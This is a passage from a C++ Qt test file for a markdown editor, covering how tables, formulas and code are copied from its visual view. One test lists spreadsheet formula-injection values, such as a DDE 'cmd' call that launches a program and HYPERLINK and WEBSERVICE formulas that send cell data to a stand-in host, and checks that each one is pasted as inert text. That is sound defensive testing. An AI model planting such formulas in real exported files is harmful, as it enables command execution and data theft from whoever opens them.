// Copying tables, formulas and code from the visual view: the entries of the
// right-click menu and the Copy button on code. Set VN_SCREENSHOT_DIR to
// save how they look.
#include "DocumentTab.h"
#include "MainWindow.h"
#include "Settings.h"
#include "Theme.h"
#include "editor/DocumentLayout.h"
#include "markdown/ImageViewer.h"
#include "markdown/MarkdownModel.h"
#include "markdown/MathMl.h"
#include "markdown/TableText.h"
#include "markdown/VisualView.h"

#include <QApplication>
#include <QClipboard>
#include <QContextMenuEvent>
#include <QDir>
#include <QElapsedTimer>
#include <QMenu>
#include <QMimeData>
#include <QPainter>
#include <QScopeGuard>
#include <QScrollBar>
#include <QSignalSpy>
#include <QStatusBar>
#include <QTemporaryDir>
#include <QTest>
#include <QTextBlock>
#include <QTextDocument>
#include <QTimer>
#include <QToolButton>
#include <QXmlStreamReader>

using namespace vn;

namespace {

class ProbeView : public VisualView
{
public:
    using VisualView::VisualView;
    using VisualView::addToContextMenu;
    using VisualView::positionAt;
};

// Editable or locked, in Scroll or in Columns: every way a document shows.
void addWays()
{
    QTest::addColumn<bool>("editable");
    QTest::addColumn<bool>("columns");
    QTest::newRow("editor, scroll") << true << false;
    QTest::newRow("editor, columns") << true << true;
    QTest::newRow("view only, scroll") << false << false;
    QTest::newRow("view only, columns") << false << true;
}

const char *tableDocument = "Some words before the table.\n\n"
                            "| Name | Count | Note |\n"
                            "|:-----|------:|:----:|\n"
                            "| pear, green | 3 | the \"best\" |\n"
                            "| $a^2$ | =1+1 | [site](https://example.org) |\n"
                            "| two<br>lines | -4 | **bold** |\n\n"
                            "Some words after it.\n";

const char *formulaDocument = "Words with $\\frac{a}{b}$ in the line.\n\n"
                              "$$\nE = mc^2 \\tag{7}\n$$\n\n"
                              "Lines: $\\begin{array}{c|c} a & b \\end{array}$ end.\n";

// `extra`: characters after each line.
QString codeDocument(int lines, int extra = 0)
{
    QString text = QStringLiteral("Words before the code.\n\n```python\n");
    for (int i = 0; i < lines; ++i)
        text += QStringLiteral("value_%1 = %1").arg(i) + QString(extra, u' ') + u'\n';
    return text + QStringLiteral("```\n\nWords after it.\n");
}

QString codeOf(int lines, int extra = 0)
{
    const QString text = codeDocument(lines, extra);
    const qsizetype from = text.indexOf(QStringLiteral("value_0"));
    return text.mid(from, text.lastIndexOf(QStringLiteral("\n```")) - from);
}

// Where the start of what `found` selects is drawn: just inside it.
QPoint pointOf(VisualView *view, const QTextCursor &found, int dx = 4)
{
    const QRectF rect = view->caretViewRect(found.selectionStart());
    if (rect.isNull() || view->showsReadColumns())
        return rect.isNull() ? QPoint(-1, -1) : QPoint(int(rect.left()) + dx, int(rect.center().y()));
    // (In Scroll that is the whole row: the first place in it that hits.)
    const QRect shown = view->viewport()->rect();
    for (int y = qMax(4, int(rect.top()) + 4); y < qMin<int>(rect.bottom(), shown.bottom()); y += 4) {
        for (int x = int(rect.left()); x < shown.right(); x += 2) {
            const int position = static_cast<ProbeView *>(view)->positionAt(QPointF(x, y));
            if (position > found.selectionStart() && position <= found.selectionEnd())
                return QPoint(x, y + 4);
        }
    }
    return QPoint(-1, -1);
}

QStringList textsOf(const QMenu &menu)
{
    QStringList texts;
    for (const QAction *action : menu.actions()) {
        if (!action->isSeparator())
            texts << action->text();
    }
    return texts;
}

QAction *actionOf(const QMenu &menu, const QString &text)
{
    for (QAction *action : menu.actions()) {
        if (action->text() == text)
            return action;
    }
    return nullptr;
}

} // namespace

class TestCopying : public QObject
{
    Q_OBJECT

private Q_SLOTS:
    void initTestCase();
    void init();
    void cleanup();

    void csvQuotesAsRfc4180();
    void aTableDoesNothingInASpreadsheet();
    void tableMenu_data() { addWays(); }
    void tableMenu();
    void htmlKeepsAlignmentSpansAndMarks();
    void picturesOfTables_data() { addWays(); }
    void picturesOfTables();
    void picturesOfTablesInAnyFont_data();
    void picturesOfTablesInAnyFont();
    void hugeTablesArePicturedWithinBounds();
    void formulaMenu_data() { addWays(); }
    void formulaMenu();
    void menuInSectionsAndNoteBoxes_data() { addWays(); }
    void menuInSectionsAndNoteBoxes();
    void enlargedFormulasFollowTheDocument();
    void mathMlOfTheUsersMacros();
    void mathMlIsWholeXml();
    void menuKey();
    void menuOfTheMouse();
    void selectionsCopyTheirSourceStill();
    void codeButton_data() { addWays(); }
    void codeButton();
    void codeButtonOnLongCode_data() { addWays(); }
    void codeButtonOnLongCode();
    void codeButtonLeavesTheFirstLineFree();
    void codeButtonOnlyOnCode();
    void screenshots_data();
    void screenshots();

private:
    void open(const QString &text, bool editable = true, bool columns = false);
    int lineOf(const QString &start) const;
    // The middle of the first letters `text` of a line, or what is drawn
    // there instead of the source.
    QPoint pointAt(const QString &text, int dx = 4);
    // The view's own part of the menu at a point.
    void menuAt(const QPoint &point, QMenu *menu);
    QWidget *codeBar() const { return m_view->viewport()->findChild<QWidget *>(QStringLiteral("CodeBar")); }
    QToolButton *codeButton(int) const { return codeBar()->findChild<QToolButton *>(); }
    bool codeBarShows() const { return codeBar() && codeBar()->isVisible(); }

    QTextDocument *m_doc = nullptr;
    MarkdownModel *m_model = nullptr;
    ProbeView *m_view = nullptr;
};

void TestCopying::initTestCase()
{
    theme::apply(*qApp);
}

void TestCopying::init()
{
    m_doc = new QTextDocument;
    m_doc->setDocumentLayout(new DocumentLayout(m_doc));
    m_model = new MarkdownModel(m_doc);
    m_view = new ProbeView(m_model);
    m_view->resize(1000, 600);
    m_view->show();
    QVERIFY(QTest::qWaitForWindowExposed(m_view));
    m_view->activateWindow();
    m_view->setFocus();
    QGuiApplication::clipboard()->clear();
}

void TestCopying::cleanup()
{
    delete m_view;
    delete m_doc;
}

void TestCopying::open(const QString &text, bool editable, bool columns)
{
    m_view->setReadMode(false);
    m_doc->setPlainText(text);
    m_model->flush();
    m_view->setTextCursor(QTextCursor(m_doc));
    m_view->setReadOnly(!editable);
    m_view->setMarkdownEditing(true); // (Locked too, as the tab has it.)
    if (columns) {
        m_view->setReadChars(50);
        m_view->setReadMode(true);
    }
    m_view->grab();
    QVERIFY(m_view->waitForMath());
    m_view->grab();
    QCOMPARE(m_view->showsReadColumns(), columns);
}

int TestCopying::lineOf(const QString &start) const
{
    for (QTextBlock b = m_doc->begin(); b.isValid(); b = b.next()) {
        if (b.text().startsWith(start))
            return b.blockNumber();
    }
    return -1;
}

QPoint TestCopying::pointAt(const QString &text, int dx)
{
    return pointOf(m_view, m_doc->find(text, 0, QTextDocument::FindCaseSensitively), dx);
}

void TestCopying::menuAt(const QPoint &point, QMenu *menu)
{
    QContextMenuEvent event(QContextMenuEvent::Mouse, point, m_view->viewport()->mapToGlobal(point));
    m_view->addToContextMenu(menu, &event);
}

void TestCopying::csvQuotesAsRfc4180()
{
    TableText table;
    table.rows = 2;
    table.cols = 3;
    const auto cell = [&table](int row, int col, const QString &text, int colSpan = 1) {
        TableText::Cell c;
        c.row = row;
        c.col = col;
        c.colSpan = colSpan;
        c.text = text;
        table.cells.push_back(c);
    };
    cell(0, 0, QStringLiteral("a,b"));
    cell(0, 1, QStringLiteral("say \"x\""));
    cell(0, 2, QStringLiteral("two\nlines"));
    cell(1, 0, QStringLiteral("=1+1"), 2);
    cell(1, 2, QStringLiteral(" @x"));
    QCOMPARE(table.csv(), QStringLiteral("\"a,b\",\"say \"\"x\"\"\",\"two\nlines\"\r\n=1+1,,\" @x\"\r\n"));
    QCOMPARE(table.plain(), QStringLiteral("a,b\tsay \"x\"\ttwo lines\n=1+1\t\t @x\n"));
    QVERIFY(table.html(false).contains(QStringLiteral("<td colspan=\"2\" style=\"mso-number-format:'\\@'\">=1+1</td>")));
}

// The document may be someone else's, and a spreadsheet runs a cell that
// starts as a formula: one that could reach something is pasted as text.
void TestCopying::aTableDoesNothingInASpreadsheet()
{
    const auto one = [](const QString &text) {
        TableText table;
        table.rows = table.cols = 1;
        TableText::Cell cell;
        cell.text = text;
        table.cells.push_back(cell);
        return table;
    };
    const QString asText = QStringLiteral("mso-number-format:'\\@'");
    for (const char *const text : {"=HYPERLINK(\"http://x/?\"&A1)", "+cmd|' /C calc'!A0", "-2+cmd|' /C calc'!A0", "@SUM(A1:A9)",
                                   " =WEBSERVICE(\"http://x\")", "='http://x/[a.xls]S'!A1", "+HYPERLINK (A1)", "=S1!$A$1",
                                   "-1+WEBSERVICE (\"http://x\")", "='file:///x.ods'#$S.A1", "=F2(1)",
                                   "=WEBSERVICE (A:A)", "=RUN ()", "+SUM ($1:$1)", "@SUM ($A:$B)"}) {
        const TableText table = one(QLatin1String(text));
        QVERIFY2(table.csv().startsWith(u'\'') || table.csv().startsWith(QLatin1String("\"'")), text);
        QVERIFY2(table.html(false).contains(asText) && table.html(true).contains(asText), text);
    }
    // However long, in a time that goes with the length.
    for (const char *const part : {"a (", "a ", "|", "' ", "a!", "1", "(", "a1:"}) {
        QElapsedTimer timer;
        timer.start();
        QVERIFY(!one(u'-' + QLatin1String(part).toString().repeated(300'000) + u'x').csv().isEmpty());
        QVERIFY2(timer.elapsed() < 5000, part);
    }
    // Words that look like one are only kept from being read as one.
    for (const char *const text : {"--verbose", "=1+1", "@media", "-", "+x", "+1 (555) 123-4567", "--verbose (optional)", "-a|--all",
                                   "@anna (lead)", "-5 (est.)", "-Wow!", "@media !important"}) {
        QCOMPARE(one(QLatin1String(text)).csv(), QLatin1String(text) + QLatin1String("\r\n"));
        QVERIFY2(one(QLatin1String(text)).html(false).contains(asText), text);
        QVERIFY2(!one(QLatin1String(text)).html(true).contains(asText), text);
    }
    // Numbers stay numbers.
    for (const char *const text : {"-5", "+3.25", "-4 %", "-$12", "-1.5e-3", "7 (of 9)", "a=f(x)", ""}) {
        QCOMPARE(one(QLatin1String(text)).csv(), QLatin1String(text) + QLatin1String("\r\n"));
        QVERIFY2(!one(QLatin1String(text)).html(false).contains(asText), text);
    }
}

void TestCopying::tableMenu()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    open(QString::fromUtf8(tableDocument), editable, columns);
    const QString before = m_doc->toPlainText();
    const int line = lineOf(QStringLiteral("| Name"));
    const QStringList entries{QStringLiteral("Copy as CSV"), QStringLiteral("Copy as HTML"), QStringLiteral("Copy as Picture")};
    QMenu menu;
    menuAt(m_view->tableCellViewRect(line, 1, 0).center(), &menu);
    QCOMPARE(textsOf(menu), entries);
    // Not on the words beside it.
    QMenu none;
    menuAt(pointAt(QStringLiteral("Some words after")), &none);
    QVERIFY(none.isEmpty());

    const QString csv = QStringLiteral("Name,Count,Note\r\n\"pear, green\",3,\"the \"\"best\"\"\"\r\na^2,=1+1,site\r\n"
                                       "\"two\nlines\",-4,bold\r\n");
    actionOf(menu, entries.at(0))->trigger();
    const QMimeData *mime = QGuiApplication::clipboard()->mimeData();
    QCOMPARE(QString::fromUtf8(mime->data(QStringLiteral("text/csv"))), csv);
    QCOMPARE(mime->text(), QString(csv).remove(u'\r'));
    if (const QString dir = qEnvironmentVariable("VN_SCREENSHOT_DIR"); !dir.isEmpty()) {
        // (To open in a spreadsheet.)
        QFile file(QDir(dir).filePath(QStringLiteral("copied-as-csv.html")));
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(mime->html().toUtf8());
    }
    // (What spreadsheets take first: cells, without what is no text.)
    QVERIFY(mime->html().contains(QStringLiteral(">=1+1</td>")));
    QVERIFY(mime->html().contains(QStringLiteral("two<br style=\"mso-data-placement:same-cell\">lines")));
    QVERIFY(!mime->html().contains(QStringLiteral("<a ")));

    actionOf(menu, entries.at(1))->trigger();
    mime = QGuiApplication::clipboard()->mimeData();
    QVERIFY(!mime->hasFormat(QStringLiteral("text/csv")));
    QVERIFY(mime->html().contains(QStringLiteral("<a href=\"https://example.org\">site</a>")));
    QCOMPARE(mime->text().split(u'\n').first(), QStringLiteral("Name\tCount\tNote"));
    QCOMPARE(m_doc->toPlainText(), before);

    // A selected cell has the entries of its commands, and these after them.
    if (editable) {
        const QRect header = m_view->tableCellViewRect(line, 0, 1);
        QTest::mouseClick(m_view->viewport(), Qt::LeftButton, {}, QPoint(header.center().x(), header.top() - 6));
        QStringList all;
        QTimer::singleShot(0, this, [&all] {
            if (auto *shown = qobject_cast<QMenu *>(QApplication::activePopupWidget())) {
                all = textsOf(*shown);
                shown->close();
            }
        });
        const QPoint inside = m_view->tableCellViewRect(line, 2, 1).center();
        QContextMenuEvent event(QContextMenuEvent::Mouse, inside, m_view->viewport()->mapToGlobal(inside));
        QApplication::sendEvent(m_view->viewport(), &event);
        QVERIFY(all.size() > 3);
        QCOMPARE(all.mid(all.size() - 3), entries);
    }
}

void TestCopying::htmlKeepsAlignmentSpansAndMarks()
{
    open(QString::fromUtf8(tableDocument));
    const int line = lineOf(QStringLiteral("| Name"));
    QMenu menu;
    menuAt(m_view->tableCellViewRect(line, 1, 0).center(), &menu);
    actionOf(menu, QStringLiteral("Copy as HTML"))->trigger();
    const QString html = QGuiApplication::clipboard()->mimeData()->html();
    QVERIFY2(html.contains(QStringLiteral("<tr><th align=\"left\">Name</th><th align=\"right\">Count</th>"
                                          "<th align=\"center\">Note</th></tr>")),
             qPrintable(html));
    QVERIFY2(html.contains(QStringLiteral("<td align=\"center\"><b>bold</b></td>")), qPrintable(html));
    // Nothing of how it is drawn here.
    QVERIFY(!html.contains(QStringLiteral("style=")));
    QVERIFY(!html.contains(QStringLiteral("font")));

    // A table written in HTML, with cells over several places.
    open(QStringLiteral("<table><tr><th>A</th><th>B</th></tr><tr><td colspan=\"2\">wide</td></tr></table>\n\nEnd\n"));
    QMenu other;
    menuAt(m_view->tableCellViewRect(0, 1, 0).center(), &other);
    QVERIFY(actionOf(other, QStringLiteral("Copy as HTML")));
    actionOf(other, QStringLiteral("Copy as HTML"))->trigger();
    const QString spanned = QGuiApplication::clipboard()->mimeData()->html();
    QVERIFY2(spanned.contains(QStringLiteral(" colspan=\"2\"")), qPrintable(spanned));
    QVERIFY2(spanned.contains(QStringLiteral(">wide</td></tr>")), qPrintable(spanned));
}

void TestCopying::picturesOfTables()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    // Longer than the view and wider than a column: whole all the same.
    QString text = QStringLiteral("Words.\n\n|");
    for (int i = 0; i < 9; ++i)
        text += QStringLiteral(" heading_number_%1 |").arg(i);
    text += QStringLiteral("\n|") + QStringLiteral("---|").repeated(9) + u'\n';
    for (int row = 0; row < 40; ++row)
        text += u'|' + QStringLiteral(" cell_with_long_text |").repeated(9) + u'\n';
    open(text + QStringLiteral("\nEnd.\n"), editable, columns);
    const int line = lineOf(QStringLiteral("| heading"));
    const RenderedBlock *block = m_view->renderedBlockOfLine(line);
    QVERIFY(block);
    QSignalSpy notices(m_view, &VisualView::notice);
    QMenu menu;
    menuAt(m_view->tableCellViewRect(line, 1, 0).center(), &menu);
    QAction *copy = actionOf(menu, QStringLiteral("Copy as Picture"));
    QVERIFY(copy);
    copy->trigger();
    const QImage image = QGuiApplication::clipboard()->image();
    QVERIFY(!image.isNull());
    QCOMPARE(notices.count(), 0);
    QVERIFY2(image.height() > 40 * 2 * m_view->fontMetrics().height(), qPrintable(QString::number(image.height())));
    if (columns)
        QVERIFY(image.width() > 2 * m_view->readColumnRect(0).width());
    // The page's background around it, and ink up to its last row and column.
    const QRgb page = theme::color(theme::Role::editor).rgb();
    QCOMPARE(image.pixel(1, 1), page);
    QCOMPARE(image.pixel(image.width() - 2, image.height() - 2), page);
    const auto ink = [&](const QRect &part) {
        int count = 0;
        for (int y = part.top(); y <= part.bottom(); ++y)
            for (int x = part.left(); x <= part.right(); ++x)
                count += image.pixel(x, y) != page;
        return count;
    };
    QVERIFY(ink(QRect(image.width() - 160, image.height() - 80, 160, 80)) > 100);
    QVERIFY(ink(QRect(0, image.height() - 80, 160, 80)) > 100);
    // The lines around the table, all four: ink along nearly the whole side.
    const int w = image.width();
    const int h = image.height();
    const auto longest = [&](QRect strip, int dx, int dy) {
        int most = 0;
        for (int i = 0; i < 24; ++i, strip.translate(dx, dy))
            most = qMax(most, ink(strip));
        return most;
    };
    QVERIFY(longest(QRect(0, 0, w, 1), 0, 1) > w - 60);
    QVERIFY(longest(QRect(0, h - 1, w, 1), 0, -1) > w - 60);
    QVERIFY(longest(QRect(0, 0, 1, h), 1, 0) > h - 60);
    QVERIFY(longest(QRect(w - 1, 0, 1, h), -1, 0) > h - 60);
}

void TestCopying::picturesOfTablesInAnyFont_data()
{
    // (Of the app's own, as they are there on every system.)
    QTest::addColumn<QString>("family");
    for (const char *const family : {"Selawik", "Inconsolata SemiExpanded", "LM Mono 10", "LM Roman 10"})
        QTest::newRow(family) << QString::fromLatin1(family);
}

// The line under the last row is in the picture, however far apart a font
// has its lines.
void TestCopying::picturesOfTablesInAnyFont()
{
    QFETCH(QString, family);
    const auto restore = qScopeGuard([] { Settings::instance().setValue(key::textFontFamily, QString()); });
    Settings::instance().setValue(key::textFontFamily, family);
    delete m_view;
    m_view = new ProbeView(m_model);
    m_view->resize(1000, 600);
    m_view->show();
    QVERIFY(QTest::qWaitForWindowExposed(m_view));
    open(QStringLiteral("| a | b |\n|---|---|\n| one | two<br>three<br>four |\n\nEnd.\n"));
    QMenu menu;
    menuAt(m_view->tableCellViewRect(0, 1, 0).center(), &menu);
    QAction *copy = actionOf(menu, QStringLiteral("Copy as Picture"));
    QVERIFY(copy);
    copy->trigger();
    const QImage image = QGuiApplication::clipboard()->image();
    QVERIFY(!image.isNull());
    const QRgb page = theme::color(theme::Role::editor).rgb();
    // From the bottom up: the page, then the line, along the whole table.
    int y = image.height() - 1;
    const auto inked = [&] {
        int count = 0;
        for (int x = 0; x < image.width(); ++x)
            count += image.pixel(x, y) != page;
        return count;
    };
    while (y > 0 && inked() == 0)
        --y;
    QVERIFY2(inked() > image.width() - 60, qPrintable(QStringLiteral("%1 of %2 at %3 of %4").arg(inked()).arg(image.width()).arg(y).arg(image.height())));
    QVERIFY2(image.height() - y < 24 && image.height() - y > 8, qPrintable(QStringLiteral("%1 of %2").arg(y).arg(image.height())));
}

void TestCopying::hugeTablesArePicturedWithinBounds()
{
    // (Of many more rows the view shows the source.)
    const auto tableOf = [](int rows) {
        QString text = QStringLiteral("| a | b |\n|---|---|\n");
        for (int row = 0; row < rows; ++row)
            text += QStringLiteral("| row %1 | words in it%2 |\n").arg(row).arg(QStringLiteral("<br>more").repeated(rows == 899 ? 2 : 0));
        return text + QStringLiteral("\nEnd.\n");
    };
    QSignalSpy notices(m_view, &VisualView::notice);
    QElapsedTimer clock;
    for (const int rows : {800, 899}) {
        open(tableOf(rows));
        QGuiApplication::clipboard()->clear();
        notices.clear();
        QMenu menu;
        menuAt(m_view->tableCellViewRect(0, 1, 0).center(), &menu);
        QAction *copy = actionOf(menu, QStringLiteral("Copy as Picture"));
        QVERIFY2(copy, qPrintable(QStringLiteral("%1 rows").arg(rows)));
        clock.start();
        copy->trigger();
        qInfo("%d rows: %lld ms", rows, clock.elapsed());
        const QImage image = QGuiApplication::clipboard()->image();
        QCOMPARE(notices.count(), 1); // Less sharp, or none at all: said so.
        if (rows == 800) {
            QVERIFY(!image.isNull());
            QVERIFY(image.height() <= 32000 && qint64(image.width()) * image.height() <= 33 * 1024 * 1024);
        } else {
            QVERIFY(image.isNull());
            // The text of it copies as ever.
            actionOf(menu, QStringLiteral("Copy as CSV"))->trigger();
            QCOMPARE(QGuiApplication::clipboard()->text().count(QStringLiteral("row ")), rows);
        }
    }
}

void TestCopying::formulaMenu()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    open(QString::fromUtf8(formulaDocument), editable, columns);
    const QStringList entries{QStringLiteral("Enlarge"), QStringLiteral("Copy LaTeX"), QStringLiteral("Copy for Word (MathML)")};
    const QString before = m_doc->toPlainText();
    QSignalSpy notices(m_view, &VisualView::notice);

    // In a line.
    QMenu inLine;
    menuAt(pointAt(QStringLiteral("$\\frac{a}{b}$")), &inLine);
    QCOMPARE(textsOf(inLine), entries);
    actionOf(inLine, entries.at(1))->trigger();
    QCOMPARE(QGuiApplication::clipboard()->text(), QStringLiteral("\\frac{a}{b}"));
    QVERIFY(actionOf(inLine, entries.at(2))->isEnabled());
    actionOf(inLine, entries.at(2))->trigger();
    const QString markup = QGuiApplication::clipboard()->text();
    QCOMPARE(markup, QStringLiteral("<math xmlns=\"http://www.w3.org/1998/Math/MathML\"><mfrac><mi>a</mi><mi>b</mi></mfrac></math>"));
#ifndef Q_OS_WIN
    QCOMPARE(QString::fromUtf8(QGuiApplication::clipboard()->mimeData()->data(QStringLiteral("application/mathml+xml"))), markup);
#endif
    QCOMPARE(notices.count(), 0);
    // Not on the words of its line.
    QMenu words;
    menuAt(pointAt(QStringLiteral("Words with")), &words);
    QVERIFY(words.isEmpty());

    // A block of its own: its number cannot go along, and that is said.
    QPoint at;
    for (int y = 0; y < m_view->viewport()->height() && at.isNull(); y += 4) {
        for (int x = 0; x < m_view->viewport()->width() && at.isNull(); x += 8) {
            QMenu probe;
            menuAt(QPoint(x, y), &probe);
            if (QAction *copy = actionOf(probe, entries.at(1))) {
                copy->trigger();
                if (QGuiApplication::clipboard()->text().startsWith(QStringLiteral("E =")))
                    at = QPoint(x + 4, y + 2);
            }
        }
    }
    QVERIFY(!at.isNull());
    QMenu own;
    menuAt(at, &own);
    QCOMPARE(textsOf(own), entries);
    actionOf(own, entries.at(1))->trigger();
    QCOMPARE(QGuiApplication::clipboard()->text(), QStringLiteral("E = mc^2 \\tag{7}"));
    actionOf(own, entries.at(2))->trigger();
    QVERIFY(QGuiApplication::clipboard()->text().contains(QStringLiteral("display=\"block\"")));
    QCOMPARE(notices.count(), 1);

    // What MathML for Word has no form for: greyed, and it says what.
    QMenu lines;
    menuAt(pointAt(QStringLiteral("$\\begin{array}{c|c} a & b \\end{array}$")), &lines);
    QCOMPARE(textsOf(lines), entries);
    QVERIFY(!actionOf(lines, entries.at(2))->isEnabled());
    QVERIFY(actionOf(lines, entries.at(2))->toolTip().contains(QStringLiteral("lines between")));
    QVERIFY(lines.toolTipsVisible());

    // Enlarged: in the picture viewer, larger than in the text, as shapes.
    actionOf(inLine, entries.at(0))->trigger();
    auto *viewer = m_view->window()->findChild<ImageViewer *>();
    QVERIFY(viewer);
    QVERIFY(viewer->image().width() > 0);
    QVERIFY(viewer->pictures().empty() || viewer->pictures().front().draw);
    QTest::keyClick(viewer, Qt::Key_Escape);
    QCoreApplication::sendPostedEvents(nullptr, QEvent::DeferredDelete);
    QVERIFY(!m_view->window()->findChild<ImageViewer *>());
    QCOMPARE(m_doc->toPlainText(), before);
}

// What is in an open foldable section is moved in, and what is in a note box
// stands in its frame: the menu finds it where it is drawn, and not beside it.
void TestCopying::menuInSectionsAndNoteBoxes()
{
    QFETCH(bool, editable);
    QFETCH(bool, columns);
    open(QStringLiteral("<details open>\n<summary>Outer</summary>\n\n<details open>\n<summary>Inner</summary>\n\n"
                        "| Name | Count |\n|---|---|\n| pear | 3 |\n\n$$\nE = mc^2\n$$\n\nWords with $x^2$ in the line.\n\n"
                        "```\nvalue = 1\n```\n\n</details>\n\n</details>\n\n"
                        "> [!NOTE]\n> | Fruit | Size |\n> |---|---|\n> | plum | 5 |\n>\n> Boxed $y^3$ here.\n\nEnd.\n"),
         editable, columns);
    const auto at = [&](const QPoint &point) {
        QMenu menu;
        menuAt(point, &menu);
        return textsOf(menu);
    };
    const QStringList table{QStringLiteral("Copy as CSV"), QStringLiteral("Copy as HTML"), QStringLiteral("Copy as Picture")};
    const QStringList formula{QStringLiteral("Enlarge"), QStringLiteral("Copy LaTeX"), QStringLiteral("Copy for Word (MathML)")};
    // The table: up to its edges (the block's place is where the view has the cell), and no further.
    const int line = lineOf(QStringLiteral("| Name"));
    const RenderedBlock *block = m_view->renderedBlockOfLine(line);
    QVERIFY(block && block->indent() > 0 && block->tableGrid());
    const QRect first = m_view->tableCellViewRect(line, 0, 0);
    const QRect last = m_view->tableCellViewRect(line, 1, 1);
    QCOMPARE(at(first.topLeft() + QPoint(2, 2)), table);
    QCOMPARE(at(last.bottomRight() - QPoint(2, 2)), table);
    QCOMPARE(at(QPoint(first.left() - 6, first.center().y())), QStringList());
    QCOMPARE(at(QPoint(last.right() + 8, last.center().y())), QStringList());
    QMenu menu;
    menuAt(first.center(), &menu);
    actionOf(menu, table.at(0))->trigger();
    QCOMPARE(QGuiApplication::clipboard()->mimeData()->data(QStringLiteral("text/csv")), QByteArray("Name,Count\r\npear,3\r\n"));
    // Its picture is the table alone, as wide as it, with ink at both ends.
    actionOf(menu, table.at(2))->trigger();
    const QImage picture = QGuiApplication::clipboard()->image();
    const qreal wide = block->tableGrid()->xs.back() - block->tableGrid()->xs.front();
    QVERIFY(qAbs(picture.width() - 2 * (wide + 16)) <= 2);
    const auto ink = [&](int from) {
        int count = 0;
        for (int y = 0; y < picture.height(); ++y) {
            for (int x = from; x < from + 40; ++x)
                count += picture.pixel(x, y) != theme::color(theme::Role::editor).rgb();
        }
        return count;
    };
    QVERIFY(ink(0) > 60 && ink(picture.width() - 40) > 60);
    // The formula of its own: in the middle of what the section has.
    const int display = lineOf(QStringLiteral("$$"));
    const RenderedBlock *own = m_view->renderedBlockOfLine(display);
    QCOMPARE(own->indent(), block->indent());
    const auto columnOf = [&](const QPoint &point) {
        int column = 0;
        while (columns && m_view->readColumnRect(column).right() < point.x())
            ++column;
        const QRect rect = m_view->readColumnRect(column);
        // (In Scroll the column starts where the first line does.)
        return columns ? QRectF(rect) : QRectF(m_view->caretViewRect(0).left(), 0, own->contentWidth(), 1);
    };
    // (It is right under the table, in the same column.)
    const QPoint inside(int(columnOf(first.center()).left() + (own->indent() + own->contentWidth()) / 2), 0);
    int found = 0;
    QMenu enlarge;
    for (int y = last.bottom() + 4; y < last.bottom() + 90 && !found; y += 3) {
        if (at(QPoint(inside.x(), y)) == formula)
            found = y;
    }
    QVERIFY(found > 0);
    menuAt(QPoint(inside.x(), found), &enlarge);
    ItemRequest opened;
    m_view->setItemHandler([&](const ItemRequest &request) {
        opened = request;
        return true;
    });
    actionOf(enlarge, formula.at(0))->trigger();
    QCOMPARE(opened.firstLine, display);
    actionOf(enlarge, formula.at(1))->trigger();
    QCOMPARE(QGuiApplication::clipboard()->text(), QStringLiteral("E = mc^2"));
    // Formulas in text, in the section and in the box, and the words beside them.
    for (const auto &[tex, after] : {std::pair("$x^2$", "in the line"), std::pair("$y^3$", "here.")}) {
        QMenu here;
        menuAt(pointAt(QLatin1String(tex)), &here);
        QCOMPARE(textsOf(here), formula);
        actionOf(here, formula.at(1))->trigger();
        QCOMPARE(QGuiApplication::clipboard()->text(), QString(QLatin1String(tex)).remove(u'$'));
        QCOMPARE(at(pointAt(QLatin1String(after))), QStringList());
    }
    QMenu boxed;
    menuAt(pointAt(QStringLiteral("plum")), &boxed);
    QCOMPARE(textsOf(boxed), table);
    actionOf(boxed, table.at(0))->trigger();
    QCOMPARE(QGuiApplication::clipboard()->mimeData()->data(QStringLiteral("text/csv")), QByteArray("Fruit,Size\r\nplum,5\r\n"));
    // The code, by the menu and by the button, which stands in its corner.
    const QPoint code = pointAt(QStringLiteral("value = 1"));
    QCOMPARE(at(code), QStringList{QStringLiteral("Copy Code")});
    QTest::mouseMove(m_view->viewport(), code);
    QVERIFY(codeBarShows());
    const QRectF column = columnOf(code);
    const QRect bar = codeBar()->geometry();
    QVERIFY2(bar.right() <= column.right() && bar.left() > column.center().x(),
             qPrintable(QStringLiteral("%1-%2 in %3-%4").arg(bar.left()).arg(bar.right()).arg(column.left()).arg(column.right())));
    QTest::mouseClick(codeButton(0), Qt::LeftButton);
    QCOMPARE(QGuiApplication::clipboard()->text(), QStringLiteral("value = 1"));
}

void TestCopying::enlargedFormulasFollowTheDocument()
{
    // Shown beside the document, a formula keeps up with its source.
    open(QStringLiteral("One $a+b$ and two $c-d$ here.\n"));
    ItemRequest request;
    m_view->setItemHandler([&request](const ItemRequest &asked) {
        request = asked;
        return true;
    });
    QMenu menu;
    menuAt(pointAt(QStringLiteral("$c-d$")), &menu);
    QVERIFY(actionOf(menu, QStringLiteral("Enlarge")));
    actionOf(menu, QStringLiteral("Enlarge"))->trigger();
    QCOMPARE(int(request.kind), int(ItemRequest::Kind::Equation));
    QVERIFY(request.make && request.refresh);
    QWidget parent;
    auto *viewer = qobject_cast<ImageViewer *>(request.make(&parent));
    QVERIFY(viewer);
    const QImage before = viewer->image();
    // Another formula before it does not change which is shown.
    QTextCursor(m_doc).insertText(QStringLiteral("Zero $z$. "));
    m_model->flush();
    m_view->grab();
    QVERIFY(m_view->waitForMath());
    ItemRefresh refreshed = request.refresh(viewer, request.picture, 0, 0);
    QCOMPARE(viewer->image(), before);
    // Its own change does.
    QTextCursor change = m_doc->find(QStringLiteral("c-d"));
    change.insertText(QStringLiteral("c-d+\\frac{e}{f}"));
    m_model->flush();
    m_view->grab();
    QVERIFY(m_view->waitForMath());
    refreshed = request.refresh(viewer, refreshed.picture, 0, 0);
    QVERIFY(refreshed.picture.endsWith(QStringLiteral("c-d+\\frac{e}{f}")));
    QVERIFY(viewer->image() != before);
}

void TestCopying::mathMlOfTheUsersMacros()
{
    const auto restore = qScopeGuard([] { Settings::instance().setValue(key::mathMacros, QVariantMap()); });
    // (\R is a name the parser has already.)
    Settings::instance().setValue(key::mathMacros, QVariantMap{{QStringLiteral("\\R"), QStringLiteral("\\mathbb{R}")},
                                                              {QStringLiteral("\\half"), QStringLiteral("\\frac{1}{2}")}});
    const mathml::Result made = mathml::fromTex(QStringLiteral("\\half \\in \\R"), false);
    QVERIFY2(!made.markup.isEmpty(), qPrintable(made.error));
    QVERIFY(made.markup.contains(QStringLiteral("<mfrac><mn>1</mn><mn>2</mn></mfrac>")));
    QVERIFY(made.markup.contains(QStringLiteral("<mi mathvariant=\"double-struck\">R</mi>")));
}

void TestCopying::mathMlIsWholeXml()
{
